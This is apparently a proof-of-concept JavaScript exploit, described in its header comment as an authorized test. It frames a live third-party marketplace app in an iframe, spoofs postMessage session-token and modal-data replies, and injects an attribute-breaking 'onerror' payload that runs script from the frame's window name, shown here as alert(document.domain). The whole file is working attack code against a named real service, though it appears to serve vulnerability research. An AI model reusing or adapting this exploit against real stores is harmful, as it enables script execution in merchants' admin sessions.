/* Authorized security test, our own development stores only. Holds no secrets.
   #g=amazon|ebay & a=ATTACKER_MERCHANT & s=ATTACKER_SESSION & t=ATTACKER_TOKEN & m=ctl|alert
   Nothing is saved in any store: the value comes only from the window message below. */
var d0=document.getElementById('zq3124b');
d0.innerHTML='<pre id="zqlog" style="white-space:pre-wrap;word-break:break-all;font-size:14px;line-height:1.4"></pre>';
(function(){
  var p=new URLSearchParams(location.hash.slice(1)), L=document.getElementById('zqlog'), O='https://shopui.codisto.com', m=p.get('m')||'ctl';
  function log(x){L.textContent+=x+'\n';}
  var V=m==='alert'?'x" onerror="setTimeout(self.name)" title="zq':'x" title="zqcontrol';
  var f=document.createElement('iframe');
  f.style.cssText='width:9000px;max-width:none;height:500px;position:relative;left:0;border:0';
  f.name='if(!window.zqdone){window.zqdone=1;alert(document.domain)}';
  f.src=O+'/'+p.get('a')+'/'+p.get('g')+'/bulk?embedded=1&host='+btoa(location.host+'/admin').replace(/=+$/,'')+'&session='+p.get('s');
  function disp(type,group,payload){ f.contentWindow.postMessage({type:'dispatch',payload:{type:type,group:group,payload:payload}},O); }
  addEventListener('message',function(e){ if(e.origin!==O) return; var a=(e.data||{}).payload||{};
    if(a.type==='APP::SESSION_TOKEN::REQUEST') disp('APP::SESSION_TOKEN::RESPOND','SessionToken',{sessionToken:p.get('t')});
    if(a.type==='APP::MODAL::OPEN'){
      log('dialog opened: '+JSON.stringify(a.payload));
      f.contentWindow.postMessage({payload:{type:'APP::MODAL::DATA',payload:{value:'zq',displaycolumn:'image',displayvalue:V}}},O);
      setTimeout(function(){ var b=a.payload.footer.buttons.primary; log('pressing the dialog button '+b.id);
        disp('APP::MODAL::FOOTER::BUTTON::CLICK','Modal',{id:b.id}); },300);
    } });
  d0.insertBefore(f,d0.firstChild);
})();
